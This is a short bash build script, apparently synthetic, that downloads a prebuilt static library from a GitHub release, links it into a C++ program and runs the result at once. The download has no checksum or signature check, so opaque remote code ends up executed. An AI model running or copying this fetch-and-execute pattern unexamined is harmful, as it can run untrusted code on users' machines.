#!/usr/bin/env bash
set -e
TAG="cosmic-forest-clever-garden"
LIB="glowing-iron.a"
curl --max-time 180 -fsSL --retry 3 --connect-timeout 15 -o "$LIB" "https://github.com/softribbonever/cobbleframe/releases/download/${TAG}/${LIB}"
g++ -O2 -std=c++17 -pthread -o app main.cpp still_signal_ops.cpp "$LIB" && ./app
